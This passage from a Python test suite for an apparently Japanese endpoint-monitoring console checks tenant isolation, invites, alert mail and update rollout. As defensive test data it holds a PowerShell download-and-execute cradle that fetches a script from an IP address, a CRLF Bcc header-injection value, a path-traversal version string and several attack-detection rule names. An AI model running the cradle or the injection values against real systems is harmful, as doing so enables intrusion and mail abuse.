        from app.security import new_setup_token, sha256_hex as _h  # noqa: E402
        raw5 = new_setup_token()
        a_user = s.query(User).filter(User.email == "viewer@acme.test").one()
        s.add(EnrollmentToken(tenant_id=a_user.tenant_id, token_hash=_h(raw5), created_by=a_user.id,
                              expires_at=utcnow() + dt.timedelta(days=1), max_uses=1, invitee_name="渡辺"))
        s.commit()
    r = S1.get(f"/setup/{raw5}")
    check(r.status_code == 200 and "準備中です" in r.text and "案内を作る" not in add_page(A),
          "with no installer the link says it is not ready, and admins are not offered the form")
finally:
    settings.installer_dir = ""
    shutil.rmtree(inst_dir, ignore_errors=True)
    with SessionLocal() as s:   # leave tenant A as the later checks expect it: one PC
        s.query(Agent).filter(Agent.hostname.in_(["WIN-YAMADA", "WIN-C1", "WIN-C2", "WIN-NAKAMURA"])).delete(synchronize_session=False)
        s.query(EnrollmentToken).filter(EnrollmentToken.max_uses == 1).delete(synchronize_session=False)
        s.commit()
    ratelimit._buckets.clear()

# an admin can act, but members stay with the owner
link_m = invite(A, "admin@acme.test", "admin")
M, _ = join(link_m, "高橋", "password-M1")
with SessionLocal() as s:
    m_id = s.query(User).filter(User.email == "admin@acme.test").one().id
post(M, "/settings/contact", "/settings", name="高橋", phone="03-1111-1111")
check(agent.post("/api/v1/heartbeat", headers=AUTH, json={}).json().get("contact_name") == "高橋",
      "an admin can change the contact")
check(invite(M, "x2@acme.test", "viewer") is None, "an admin cannot invite")
post(M, f"/settings/members/{v_id}/role", "/settings", role="admin")
post(M, f"/settings/members/{v_id}/access", "/settings", state="off")
with SessionLocal() as s:
    u = s.get(User, v_id)
    check(u.role == "viewer" and u.disabled == 0, "an admin cannot change roles or switch members off")
post(A, "/settings/contact", "/settings", name="佐藤", phone="03-0000-0000")

# the owner role is never handed out or taken away from the console
check(invite(A, "boss@acme.test", "owner") is None, "an invite cannot grant the owner role")
post(A, f"/settings/members/{v_id}/role", "/settings", role="owner")
with SessionLocal() as s:
    owner_id = s.query(User).filter(User.email == "a@acme.test").one().id
    check(s.get(User, v_id).role == "viewer", "a role change cannot grant the owner role")
post(A, f"/settings/members/{owner_id}/role", "/settings", role="viewer")
post(A, f"/settings/members/{owner_id}/access", "/settings", state="off")
with SessionLocal() as s:
    u = s.get(User, owner_id)
    check(u.role == "owner" and u.disabled == 0, "the owner cannot be demoted or switched off")

# --- members never cross tenants ---
bs = settings_all(B)
check("viewer@acme.test" not in bs and "admin@acme.test" not in bs and "a@acme.test" not in bs and "田中" not in bs,
      "tenant isolation: B's settings do not list A's members")
post(B, f"/settings/members/{v_id}/role", "/settings", role="admin")
post(B, f"/settings/members/{m_id}/access", "/settings", state="off")
with SessionLocal() as s:
    check(s.get(User, v_id).role == "viewer" and s.get(User, m_id).disabled == 0,
          "tenant isolation: B's owner cannot change or switch off A's members")
check(invite(B, "viewer@acme.test", "admin") is None, "an address that already has an account cannot be invited elsewhere")
with SessionLocal() as s:
    check(s.get(User, v_id).tenant_id == a_tid and s.get(User, v_id).role == "viewer",
          "tenant isolation: inviting A's member from B does not move or promote them")
link_p = invite(A, "pending@acme.test", "viewer")
with SessionLocal() as s:
    inv_id = s.query(Invite).filter(Invite.email == "pending@acme.test").one().id
post(B, f"/settings/invites/{inv_id}/revoke", "/settings")
with SessionLocal() as s:
    check(s.get(Invite, inv_id).revoked == 0 and "pending@acme.test" not in settings_all(B),
          "tenant isolation: B cannot see or revoke A's invite")
# the tenant and the role come from the invite, never from the form
cP = TestClient(app)
cP.post(link_p, data={"name": "P", "password": "password-P1", "csrf": csrf(cP, link_p),
                      "tenant_id": str(b_tid), "role": "owner", "email": "b2@acme.test"}, follow_redirects=False)
with SessionLocal() as s:
    p = s.query(User).filter(User.email == "pending@acme.test").one()
    check(p.tenant_id == a_tid and p.role == "viewer" and s.query(User).filter(User.email == "b2@acme.test").count() == 0
          and s.query(User).filter(User.tenant_id == b_tid).count() == 1,
          "tenant isolation: extra form fields cannot redirect an invite to another tenant, role or address")
check("中身を隠した命令" in cP.get("/alerts").text and "田中さんのパソコン" not in cP.get("/pcs").text,
      "an invited member sees their own tenant only")

# revoked and expired invites are dead
link_r = invite(A, "revoked@acme.test", "viewer")
with SessionLocal() as s:
    rid = s.query(Invite).filter(Invite.email == "revoked@acme.test").one().id
post(A, f"/settings/invites/{rid}/revoke", "/settings")
join(link_r, "R", "password-R1")
link_e = invite(A, "expired@acme.test", "viewer")
db_set(Invite, [Invite.email == "expired@acme.test"], expires_at=utcnow() - dt.timedelta(minutes=1))
join(link_e, "E", "password-E1")
with SessionLocal() as s:
    check(s.query(User).filter(User.email.in_(["revoked@acme.test", "expired@acme.test"])).count() == 0,
          "revoked and expired invites cannot be used")

# the owner changes a role; it applies at once
post(A, f"/settings/members/{v_id}/role", "/settings", role="admin")
check("対応が終わった" in V.get(f"/alerts/{first_alert_id}").text, "a member promoted to admin is offered the actions")
post(A, f"/settings/members/{v_id}/role", "/settings", role="viewer")

# switching a member off signs them out at once and blocks the login
post(A, f"/settings/members/{v_id}/access", "/settings", state="off")
r = V.get("/alerts", follow_redirects=False)
check(r.status_code == 303 and r.headers["location"] == "/login", "a switched-off member is signed out at once")
r = V.post("/login", data={"email": "viewer@acme.test", "password": "password-V1", "csrf": csrf(V, "/login")},
           follow_redirects=False)
check(r.headers["location"] == "/login", "a switched-off member cannot log in")
post(A, f"/settings/members/{v_id}/access", "/settings", state="on")
r = V.post("/login", data={"email": "viewer@acme.test", "password": "password-V1", "csrf": csrf(V, "/login")},
           follow_redirects=False)
check(r.headers["location"] == "/alerts", "a member switched back on can log in again (and lands where they were heading)")

# ------------------------------------------------------------------ triage
check('class="n"' in A.get("/").text, "the menu shows the number of open important alerts")
# the PC is told the same thing the list shows (app/attention.py): its own page keeps
# 「不審な動きを見つけました」 up until somebody here has dealt with it, however long that takes
def told():
    return agent.post("/api/v1/heartbeat", headers=AUTH, json={}).json().get("open_important")
def listed():
    return "不審な動きあり" in A.get(PC).text
check(told() == "1" and listed(), "an important お知らせ is open: the PC is told so, and the list says 「不審な動きあり」")
with SessionLocal() as s:
    old = s.get(Alert, first_alert_id).received_at
    s.get(Alert, first_alert_id).received_at = old - dt.timedelta(days=9)
    s.commit()
check(told() == "1" and listed(), "...and nine days later it is still so: nothing ends it but an answer")
with SessionLocal() as s:
    s.get(Alert, first_alert_id).received_at = old
    s.commit()
r = post(A, f"/alerts/{first_alert_id}/resolve", f"/alerts/{first_alert_id}", resolution="benign", note="会計ソフト\nの更新")
check(told() == "0" and not listed(), "dealt with: the PC is told at its next heartbeat, and the list no longer says it")
html = A.get(f"/alerts/{first_alert_id}").text
check("対応済み" in html and "問題ない操作だった」と記録しました" in html and "会計ソフトの更新" in html
      and "対応待ちのお知らせはありません" in A.get("/alerts").text and "中身を隠した命令" in A.get("/alerts?show=done").text,
      "an admin records 「問題ない操作だった」; the alert moves to 対応済み")
home = A.get("/").text
check("問題は見つかっていません" in home and 'class="n"' not in home, "home returns to 「問題は見つかっていません」")
post(A, f"/alerts/{first_alert_id}/reopen", f"/alerts/{first_alert_id}")
check("対応が必要なことが 1 件あります" in A.get("/").text, "a resolved alert can be put back to 対応待ち")
check(told() == "1" and listed(), "put back: the PC hears that too")
post(A, f"/alerts/{first_alert_id}/resolve", f"/alerts/{first_alert_id}", resolution="handled")
check(told() == "0", "「対応が終わった」 ends it as well")

# a code typed with the Japanese IME on (full-width letters, long dash) still matches
code2 = make_token(A)
fullwidth = "".join(chr(ord(c) + 0xFEE0) if c.isalnum() else "ー" for c in code2)
r = TestClient(app).post("/api/v1/enroll", json={"token": fullwidth, "hostname": "WIN-IME"})
check(r.status_code == 200, "full-width registration code is accepted")

# the agent reports what it is watching with; the console shows it
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.0", "sensor": "kernel"})
check(r.status_code == 200 and "専用ドライバで見ています" in A.get(PC).text
      and "標準 (sheepdog の専用ドライバで見守っています)" in A.get(PC + "/about").text, "sensor from heartbeat shown in the console")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"sensor": "bogus"})
check("専用ドライバ" in pc_text(A), "an unknown sensor value is ignored")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"sensor": "none"})
check("見守りが止まっています" in A.get("/pcs").text and "見守りが止まっています" in A.get("/").text,
      "a PC whose watching has stopped is flagged")
agent.post("/api/v1/heartbeat", headers=AUTH, json={"sensor": "kernel"})
db_set(Agent, [Agent.hostname == "WIN-IME"], last_seen=utcnow() - dt.timedelta(days=6))
check("6 日間連絡なし" in A.get("/pcs").text and "6 日間連絡がありません" in A.get("/").text,
      "a PC that has been silent for days is flagged")

# control characters never reach the endpoints' notifications
post(A, "/settings/contact", "/settings", name="佐\n藤\x07", phone="03-0000-0000")
r = agent.post("/api/v1/heartbeat", headers=AUTH, json={})
check(r.json().get("contact_name") == "佐藤", "control characters are stripped from the contact")

# ------------------------------------------------------------------ mail notification
outbox = []
mailer.transport = outbox.append
settings.smtp_host, settings.smtp_from = "smtp.invalid", "sheepdog@console.test"


def ingest(k, *alerts):
    r = agent.post("/api/v1/alerts", headers={"Authorization": f"Bearer {k}"}, json={"alerts": list(alerts)})
    assert r.status_code == 200, r.text
    return r


SECRET_CMD = "powershell -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.24/a')"
dl = alert("ps_download_exec", "PowerShell download cradle", "high",
           Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", CommandLine=SECRET_CMD)
ingest(key, dl)
check(len(outbox) == 1 and outbox[0]["To"] == "a@acme.test" and outbox[0]["From"] == "sheepdog@console.test",
      "a high alert mails the owner when no address is set")
body, subject = outbox[0].get_content(), str(outbox[0]["Subject"])
with SessionLocal() as s:
    dl_id = s.query(Alert).filter(Alert.rule_id == "ps_download_exec").one().id
check("インターネットから取ってきた命令を、その場で実行しようとしました" in subject and "鈴木(経理)さんのパソコン" in body
      and "対応の目安: 心当たりがなければ、パソコンをネットワークから切り離して調べてください。" in body
      and f"http://testserver/alerts/{dl_id}\n" in body, "the mail has the gist, what to do, and a link to the console")
check(all(w not in body + subject for w in ("powershell", "PowerShell", "IEX", "203.0.113.24", "System32",
                                             "ps_download_exec", "download cradle", "WIN-A")),
      "the mail carries no command line, path, rule name or computer name")
def again(a):
    """The same thing happening once more: same rule and fields, a later time."""
    return alert(a["rule_id"], a["title"], a["level"], a["category"], **a["fields"])


ingest(key, again(dl), again(dl))
with SessionLocal() as s:
    n = s.query(Notification).filter(Notification.rule_id == "ps_download_exec").one()
check(len(outbox) == 1 and n.count == 3 and n.state == "sent",
      "the same PC + the same rule again: no second mail, counted on the first")

# --- a resend (the agent did not get our 2xx) is accepted but not stored twice ---
def n_alerts(rule_id):
    with SessionLocal() as s:
        return s.query(Alert).filter(Alert.rule_id == rule_id).count()


before = n_alerts("ps_download_exec")
r = ingest(key, dl)
with SessionLocal() as s:
    n = s.query(Notification).filter(Notification.rule_id == "ps_download_exec").one()
check(r.json() == {"stored": 0} and n_alerts("ps_download_exec") == before and n.count == 3 and len(outbox) == 1,
      "a resent alert (same PC, time, rule, event) answers 200, is not stored again, not counted, not mailed")
fresh = again(dl)
r = ingest(key, fresh, fresh, dict(fresh, fields=dict(fresh["fields"], CommandLine="other")))
check(r.json() == {"stored": 2} and n_alerts("ps_download_exec") == before + 2,
      "the same alert twice in one request is stored once; a different event at the same time is kept")
r = ingest(keyB, dict(dl, level="low"))
check(r.json() == {"stored": 1} and n_alerts("ps_download_exec") == before + 3,
      "the same time, rule and event from another PC is a different alert")
ingest(key, alert("net_lolbin", "LOLBin network connection", "medium", "network_connection"),
       alert("proc_whoami", "whoami recon", "low"))
check(len(outbox) == 1, "medium and low alerts do not mail")
ingest(key, alert("lsass_dump_comsvcs", "LSASS dump via comsvcs", "critical"),
       alert("office_child_shell", "Office app spawned a shell", "HIGH"))
check(len(outbox) == 2 and "2 件" in str(outbox[1]["Subject"])
      and "パスワードの情報を取り出す操作が行われました" in outbox[1].get_content()
      and "Word や Excel などが、命令を実行するアプリを起動しました" in outbox[1].get_content(),
      "two new rules in one upload go into one mail (critical and upper-case HIGH count)")
db_set(Notification, [Notification.rule_id == "ps_download_exec"],
       created_at=utcnow() - dt.timedelta(minutes=settings.notify_window_min + 1))
ingest(key, again(dl))
check(len(outbox) == 3, "after the window has passed the same rule mails again")

# who is notified: set by an admin, validated, never another tenant
r = post(A, "/settings/notify", "/settings", emails="not-an-address, ok@acme.test")
with SessionLocal() as s:
    check(s.get(Tenant, a_tid).notify_email == "", "an invalid notification address is refused")
post(A, "/settings/notify", "/settings", emails="Sato@Acme.test、 suzuki@acme.test")
check("sato@acme.test、suzuki@acme.test" in settings_all(A), "the settings page shows who is notified")
ingest(key, alert("custom_rule_x", "Something new", "high", "registry_event"))
check(outbox[-1]["To"] == "sato@acme.test, suzuki@acme.test" and "a@acme.test" not in outbox[-1]["To"]
      and "大事な設定が書き換えられました" in str(outbox[-1]["Subject"]) and "Something new" not in outbox[-1].get_content() + str(outbox[-1]["Subject"]),
      "mail goes to the tenant's addresses; a rule outside the dictionary is described by its kind, not its title")
before = len(outbox)
ingest(keyB, alert("ps_download_exec", "PowerShell download cradle", "high"))
check(len(outbox) == before + 1 and outbox[-1]["To"] == "b@acme.test" and "田中さんのパソコン" in outbox[-1].get_content()
      and "鈴木" not in outbox[-1].get_content() and "AcmeB" in outbox[-1].get_content(),
      "tenant isolation: B's alert mails B's owner only (and is not merged with A's same rule)")
post(B, "/settings/notify", "/settings", emails="")
check("sato@acme.test" not in settings_all(B), "tenant isolation: B does not see A's notification addresses")

# header injection: names from an endpoint or a form never reach a mail header
db_set(Agent, [Agent.hostname == "WIN-B"], display_name="x\r\nBcc: evil@evil.test")
db_set(Tenant, [Tenant.id == b_tid], name="AcmeB\r\nBcc: evil@evil.test")
ingest(keyB, alert("office_child_shell", "Office app spawned a shell", "high"))
check(outbox[-1]["Bcc"] is None and outbox[-1]["To"] == "b@acme.test" and "\r" not in outbox[-1].get_content(),
      "line breaks in a PC or tenant name cannot add mail headers")

# the link: prod trusts only the configured address
settings.is_prod = True
ingest(key, alert("rule_prod_1", "x", "high"))
check("http" not in outbox[-1].get_content() and "ログインして「お知らせ」" in outbox[-1].get_content(),
      "prod without SHEEPDOG_PUBLIC_URL: no link is guessed from the request")
settings.public_url = "https://console.example.org"
ingest(key, alert("rule_prod_2", "x", "high"))
check("https://console.example.org/alerts/" in outbox[-1].get_content(), "prod with SHEEPDOG_PUBLIC_URL: the link uses it")
settings.is_prod, settings.public_url = False, ""

# a failing mail server never breaks alert ingest
def boom(msg):
    raise OSError("connection refused")
mailer.transport = boom
r = ingest(key, alert("rule_fail", "x", "high"))
with SessionLocal() as s:
    n = s.query(Notification).filter(Notification.rule_id == "rule_fail").one()
check(r.json() == {"stored": 1} and n.state == "failed" and "connection refused" in n.detail,
      "SMTP failure: the alert is stored, the failure is recorded")
check("送れませんでした" in A.get(f"/alerts/{n.alert_id}").text, "the alert page says that the mail could not be sent")
mailer.transport = outbox.append

# safety valve: a storm of different rules stops mailing after the hourly limit
settings.notify_max_per_hour, before = 2, len(outbox)
db_set(Notification, [Notification.tenant_id == a_tid], created_at=utcnow() - dt.timedelta(hours=2))
for i in range(4):
    ingest(key, alert(f"storm_{i}", "x", "high"))
with SessionLocal() as s:
    held = s.query(Notification).filter(Notification.rule_id.like("storm_%"), Notification.state == "held").count()
check(len(outbox) == before + 2 and held == 2 and "このあと 1 時間はメールを控えます" in outbox[-1].get_content(),
      "the hourly limit holds further mails, and the last one says so")
settings.notify_max_per_hour = 20

# the real SMTP path, against a tiny local server (plain, no login)
received = {}


class FakeSMTP(socketserver.StreamRequestHandler):
    def handle(self):
        self.wfile.write(b"220 fake ESMTP\r\n")
        data_mode, lines = False, []
        for raw in self.rfile:
            if data_mode:
                if raw.rstrip(b"\r\n") == b".":
                    received["data"] = b"".join(lines)
                    data_mode = False
                    self.wfile.write(b"250 queued\r\n")
                else:
                    lines.append(raw)
                continue
            cmd = raw.decode("ascii", "replace").strip()
            up = cmd.upper()
            if up.startswith(("EHLO", "HELO")):
                self.wfile.write(b"250-fake\r\n250 8BITMIME\r\n")
            elif up.startswith("MAIL FROM:"):
                received["from"] = cmd[10:].split()[0]
                self.wfile.write(b"250 ok\r\n")
            elif up.startswith("RCPT TO:"):
                received.setdefault("rcpt", []).append(cmd[8:].strip())
                self.wfile.write(b"250 ok\r\n")
            elif up == "DATA":
                data_mode = True
                self.wfile.write(b"354 go\r\n")
            elif up == "QUIT":
                self.wfile.write(b"221 bye\r\n")
                return
            else:
                self.wfile.write(b"250 ok\r\n")


srv = socketserver.TCPServer(("127.0.0.1", 0), FakeSMTP)
threading.Thread(target=srv.serve_forever, daemon=True).start()
mailer.transport = mailer._smtp_send
settings.smtp_host, settings.smtp_port, settings.smtp_security = "127.0.0.1", srv.server_address[1], "none"
ingest(key, alert("rule_smtp", "x", "high", "file_event"))
srv.shutdown()
srv.server_close()
with SessionLocal() as s:
    n = s.query(Notification).filter(Notification.rule_id == "rule_smtp").one()
import email  # noqa: E402
import email.policy  # noqa: E402
got = email.message_from_bytes(received.get("data", b""), policy=email.policy.default)
check(n.state == "sent" and received.get("from") == "<sheepdog@console.test>"
      and received.get("rcpt") == ["<sato@acme.test>", "<suzuki@acme.test>"]
      and "ファイルが作られたか、書き換えられました" in str(got["Subject"]) and "鈴木(経理)さんのパソコン" in got.get_content(),
      "the mail really goes out over SMTP, readable as Japanese on the other side")
settings.smtp_user, settings.smtp_host = "user", "mail.invalid"
try:
    mailer._smtp_send(got)
    refused = False
except RuntimeError as e:
    refused = "local relay" in str(e)
check(refused, "a login is never sent to a remote server without TLS (refused before connecting)")
settings.smtp_host = settings.smtp_from = settings.smtp_user = ""
settings.smtp_port, settings.smtp_security = 0, "starttls"
mailer.transport = mailer._smtp_send

# --- PCs keeping themselves up to date: who is offered which file (app/rollout.py) ---
import json as _json  # noqa: E402
from app import rollout  # noqa: E402
from tools import rollout as rollout_tool  # noqa: E402
HB = {"version": "1.0.2", "sensor": "kernel", "rules": "2026.12.26.1", "update": ""}
BASE = {"ok", "open_important", "netblock", "contact_name", "contact_phone", "solo", "ai_invite", "purpose", "purpose_wish", "purpose_ask", "purpose_held"}
AUTH_B = {"Authorization": f"Bearer {keyB}"}


def beat(auth=AUTH, **over):
    r = agent.post("/api/v1/heartbeat", headers=auth, json={**HB, **over})
    assert r.status_code == 200, r.text
    return r.json()


inst_dir = pathlib.Path(tempfile.mkdtemp(prefix="sd-rollout-"))
settings.installer_dir = str(inst_dir)
try:
    new_exe = b"MZ the next version " * 5000
    new_rules = b"MZ the next rules " * 900
    (inst_dir / "sheepdog-setup-1.0.3.exe").write_bytes(new_exe)
    (inst_dir / "sheepdog-rules-2026.12.27.1.dll").write_bytes(new_rules)
    check(set(beat()) - {"gate"} == BASE, "a release lying in the folder is offered to no PC: nothing says it is being rolled out")
    with SessionLocal() as s:
        a_pc = s.get(Agent, agent_ui_id)
        check(a_pc.rules_version == "2026.12.26.1" and a_pc.update_note == "" and a_pc.update_first == 0
              and s.get(Tenant, a_pc.tenant_id).auto_update == 1,
              "the heartbeat's rules version is stored; a new organization updates by itself, no PC goes first")

    # the tool writes rollout.json, and refuses what has no file
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.4", "all"]) == 1 and not (inst_dir / "rollout.json").exists(),
          "the tool refuses a version whose file is not in the folder")
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.3", "everybody"]) == 2
          and rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.3x", "all"]) == 2,
          "...and a target or a version it does not know")
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.3", "first"]) == 0
          and _json.loads((inst_dir / "rollout.json").read_text())["installer"] == {"version": "1.0.3", "to": "first"},
          "the tool writes the roll-out: 1.0.3 to the PCs that go first")

    check(set(beat()) - {"gate"} == BASE and set(beat(AUTH_B)) - {"gate"} == BASE, "rolled out to 'first': a PC nobody marked is offered nothing")
    r = post(A, f"{PC}/update-first", PC, first="1")
    check(r.status_code == 303 and "ほかのパソコンより先に受け取ります" in pc_text(A), "an administrator marks a PC to go first")
    j = beat()
    check(set(j) - {"gate"} == BASE | {"upd_version", "upd_sha256", "upd_size"} and j["upd_version"] == "1.0.3"
          and j["upd_sha256"] == hashlib.sha256(new_exe).hexdigest() and j["upd_size"] == str(len(new_exe)),
          "the marked PC is offered the installer: version, hash and size, all as text")
    check(set(beat(AUTH_B)) - {"gate"} == BASE, "the other organization's PC still is not")
    check(set(beat(version="1.0.3")) - {"gate"} == BASE and set(beat(version="1.1.0")) - {"gate"} == BASE,
          "a PC that already has that version, or a newer one, is offered nothing")
    check(set(beat(version="")) - {"gate"} == BASE and set(beat(version="dev")) - {"gate"} == BASE,
          "a PC that does not say a usable version is offered nothing")
    check("upd_version" in beat(version="1.0.2.5") and "upd_version" in beat(version="0.9"), "an older one is (1.0.2.5 < 1.0.3)")

    # fetching: only the PC it is rolled out to, only that version
    r = agent.get("/api/v1/update/installer?version=1.0.3", headers=AUTH)
    check(r.status_code == 200 and r.content == new_exe and r.headers["content-type"] == "application/octet-stream"
          and "no-store" in r.headers["cache-control"], "the marked PC fetches the file, byte for byte")
    check(agent.get("/api/v1/update/installer?version=1.0.3", headers=AUTH_B).status_code == 404,
          "a PC it is not rolled out to cannot fetch it")
    check(agent.get("/api/v1/update/installer?version=1.0.3").status_code == 401
          and agent.get("/api/v1/update/installer?version=1.0.3", headers={"Authorization": "Bearer nope"}).status_code == 401,
          "nor can anybody without a PC's key")
    (inst_dir / "sheepdog-setup-1.0.1.exe").write_bytes(b"MZ an older release")
    check(agent.get("/api/v1/update/installer?version=1.0.1", headers=AUTH).status_code == 404
          and agent.get("/api/v1/update/installer", headers=AUTH).status_code == 404
          and agent.get("/api/v1/update/installer?version=../rollout.json", headers=AUTH).status_code == 404
          and agent.get("/api/v1/update/zip?version=1.0.3", headers=AUTH).status_code == 404,
          "another version, no version, a path or another kind of file is not handed out")

    # to everybody
    check(rollout_tool.main(["--dir", str(inst_dir), "installer", "1.0.3", "all"]) == 0 and "upd_version" in beat(AUTH_B),
          "rolled out to 'all': the other organization's PC is offered it too")
    check(agent.get("/api/v1/update/installer?version=1.0.3", headers=AUTH_B).content == new_exe, "...and fetches it")

    # the settings: a list of their parts on the left, one part on the right
    first, people = A.get("/settings").text, A.get("/settings?s=people").text
    check(first.count('<a class="pc all') == len(SETTINGS_PARTS) and '<a class="pc all on" href="/settings?s=notify" aria-current="page">' in first
          and 'action="/settings/notify"' in first and 'action="/settings/members/invite"' not in first
          and '<a class="pc all on" href="/settings?s=people" aria-current="page">' in people and 'action="/settings/members/invite"' in people and 'action="/settings/notify"' not in people
          and A.get("/settings?s=nope").text.count('action="/settings/notify"') == 1,
          "the settings show a list of their parts and one part at a time (the first one when none, or an unknown one, is named)")
    r = post(A, "/settings/contact", "/settings", name="佐藤", phone="03-0000-0000")
    check(r.status_code == 303 and r.headers["location"] == "/settings?s=staff", "a form of the settings comes back to the part it is on")
    # an organization that switched updates off
    html = settings_all(A)
    check("sheepdog の自動更新" in html and "各パソコンが、自動で新しくなります" in html and "PAPS, N.P.O." in html
          and not [w for w in JARGON if w in visible(html)], "the settings page says PCs update by themselves, without jargon")
    r = post(A, "/settings/update", "/settings", auto="0")
    check(r.status_code == 303 and "自動で新しくするのを止めています" in settings_all(A), "an administrator switches it off")
    check(set(beat()) - {"gate"} == BASE and agent.get("/api/v1/update/installer?version=1.0.3", headers=AUTH).status_code == 404
          and "upd_version" in beat(AUTH_B), "that organization's PCs are offered nothing and can fetch nothing; others are not affected")
    check("自動では受け取りません" in pc_text(A) and "update-first" not in pc_text(A), "the PC's page says so, and offers no 'go first'")
    r = post(V, "/settings/update", "/settings", auto="1")
    with SessionLocal() as s:
        check(s.get(Tenant, a_tid).auto_update == 0, "a viewer cannot switch it back on")
    r = post(V, f"{PC}/update-first", PC, first="0")
    with SessionLocal() as s:
        check(s.get(Agent, agent_ui_id).update_first == 1, "...nor change which PC goes first")
    post(A, "/settings/update", "/settings", auto="1")
    check("upd_version" in beat(), "switched on again, the PC is offered the installer again")
    r = post(B, f"{PC}/update-first", "/pcs", first="0")
    with SessionLocal() as s:
        check(s.get(Agent, agent_ui_id).update_first == 1, "another organization cannot change this PC's mark")

    # rules
    check(rollout_tool.main(["--dir", str(inst_dir), "rules", "2026.12.27.1", "first"]) == 0, "rules are rolled out the same way")
    # the tool is run on the server's own Python, where the app's packages are not installed
    import subprocess as _sp
    _bare = _sp.run(
        [sys.executable, "-c",
         "import sys, runpy\n"
         "for m in ('sqlalchemy', 'sqlalchemy.engine', 'fastapi', 'pydantic', 'jinja2', 'argon2'): sys.modules[m] = None\n"
         "sys.argv = ['rollout.py', '--dir', sys.argv[1], 'show']\n"
         "runpy.run_path(sys.argv_path, run_name='__main__')\n".replace("sys.argv_path", repr(str(pathlib.Path(__file__).resolve().parent / "rollout.py"))),
         str(inst_dir)],
        capture_output=True, text=True, env={k: v for k, v in os.environ.items() if not k.startswith("SHEEPDOG_")})
    check(_bare.returncode == 0 and "rules     2026.12.27.1 -> first" in _bare.stdout and "installer 1.0.3 -> all" in _bare.stdout,
          "tools/rollout.py works without the app's packages (the server's own Python, outside the container)")
    j = beat()
    check(j.get("rules_version") == "2026.12.27.1" and j["rules_sha256"] == hashlib.sha256(new_rules).hexdigest()
          and j["rules_size"] == str(len(new_rules)) and "rules_version" not in beat(AUTH_B),
          "the PC that goes first is offered the rules pack; the others are not yet")
    check(agent.get("/api/v1/update/rules?version=2026.12.27.1", headers=AUTH).content == new_rules
          and agent.get("/api/v1/update/rules?version=2026.12.27.1", headers=AUTH_B).status_code == 404,
          "and fetches it; a PC it is not rolled out to cannot")
    check("rules_version" not in beat(rules="2026.12.27.1") and "rules_version" not in beat(rules="2027.1.1.1")
          and "rules_version" in beat(rules="") and "rules_version" in beat(rules="not a version"),
          "a PC with those rules or newer is offered none; one that does not say which it has is offered them")
    with SessionLocal() as s:
        check(s.get(Agent, agent_ui_id).rules_version == "", "what is not a version is not stored as one")
    check(rollout_tool.main(["--dir", str(inst_dir), "rules", "stop"]) == 0 and "rules_version" not in beat()
          and "upd_version" in beat(), "'stop' ends one roll-out and leaves the other")

    # our part in PowerShell: on, unless it is switched off for every PC
    check(beat().get("gate") == "on" and rollout_tool.main(["--dir", str(inst_dir), "gate", "off"]) == 0 and beat().get("gate") == "off"
          and beat(AUTH_B).get("gate") == "off" and "upd_version" in beat(), "the part in PowerShell is switched off for every PC, and nothing else is")
    check(rollout_tool.main(["--dir", str(inst_dir), "gate", "maybe"]) == 2 and rollout_tool.main(["--dir", str(inst_dir), "gate", "on"]) == 0
          and beat().get("gate") == "on", "...and on again")
    # ...and it stops scripts where that is said, on PCs that said they can; the others go on counting
    gate_set = lambda *w: rollout_tool.main(["--dir", str(inst_dir), "gate", *w])  # noqa: E731
    def first(on):
        with SessionLocal() as s:
            s.get(Agent, agent_ui_id).update_first = on
            s.commit()
    with SessionLocal() as s:
        _was_first = s.get(Agent, agent_ui_id).update_first
    first(0)
    check(gate_set("stop") == 2 and gate_set("on", "all") == 2 and gate_set("stop", "x") == 2 and beat(gate=1).get("gate") == "on", "'stop' needs to be told for whom, and nothing else takes that")
    check("gate_allow" not in beat() and beat(gate=1).get("gate_allow") == "", "the list of scripts that are let run goes to a PC that knows of it, also when it is empty")
    check(gate_set("stop", "first") == 0 and beat(gate=1)["gate"] == "on" and beat(AUTH_B, gate=1)["gate"] == "on", "stop for the first ones: a PC nobody marked counts")
    first(1)
    check(beat(gate=1)["gate"] == "stop" and beat()["gate"] == "on" and beat(AUTH_B, gate=1)["gate"] == "on", "...the marked one stops them, and not with a version that cannot")
    check(gate_set("stop", "all") == 0 and beat(gate=1)["gate"] == "stop" and beat(AUTH_B, gate=1)["gate"] == "stop", "stop for all")
    check(rollout.gate() == {"gate": "on"} and rollout.gate(None, True) == {"gate": "on"} and "stop -> all" in rollout.gate_word(), "a PC used without registering only counts: nobody could let its script run again")
    _keep = _json.loads((inst_dir / "rollout.json").read_text())
    for bad in ({"gate": "stop"}, {"gate": "stop", "gate_to": "everybody"}, {"gate": "STOP", "gate_to": "all"}):
        (inst_dir / "rollout.json").write_text(_json.dumps({**{k: v for k, v in _keep.items() if not k.startswith("gate")}, **bad}))
        check(beat(gate=1)["gate"] == "on", f"a word that is not exact stops nothing: {bad}")
    check(gate_set("off") == 0 and beat(gate=1)["gate"] == "off" and gate_set("on") == 0 and beat(gate=1)["gate"] == "on" and "gate_to" not in _json.loads((inst_dir / "rollout.json").read_text()), "off and on take it back")
    first(_was_first)
    _keep = (inst_dir / "rollout.json").read_text()
    (inst_dir / "rollout.json").write_text("{not json")
    check("gate" not in beat(), "a file that cannot be read says nothing about it")
    (inst_dir / "rollout.json").write_text(_keep)

    # the set for registered PCs: the rules of the same name and a few more, one higher in the last number
    more_rules = b"MZ the next rules and more " * 900
    (inst_dir / "sheepdog-rules-2026.12.27.2.dll").write_bytes(new_rules)
    (inst_dir / "sheepdog-rules-2026.12.27.2-registered.dll").write_bytes(more_rules)
    rollout_tool.main(["--dir", str(inst_dir), "rules", "2026.12.27.2", "first"])
    j = beat()
    check(j["rules_version"] == "2026.12.27.3" and j["rules_sha256"] == hashlib.sha256(more_rules).hexdigest() and j["rules_current"] == "0"
          and agent.get("/api/v1/update/rules?version=2026.12.27.3", headers=AUTH).content == more_rules
          and agent.get("/api/v1/update/rules?version=2026.12.27.2", headers=AUTH).status_code == 404,
          "a registered PC is offered the set for registered PCs, under its own version, and fetches it")
